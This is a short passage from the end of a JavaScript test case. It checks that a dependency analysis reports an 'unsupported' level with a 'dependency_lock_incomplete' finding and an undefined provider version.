      })),
    ],
  });
  expect(result.level).toBe("unsupported");
  expect(result.findings.map((item) => item.code)).toContain("dependency_lock_incomplete");
  expect(result.rootProviderRequirements[0]?.version).toBeUndefined();
});
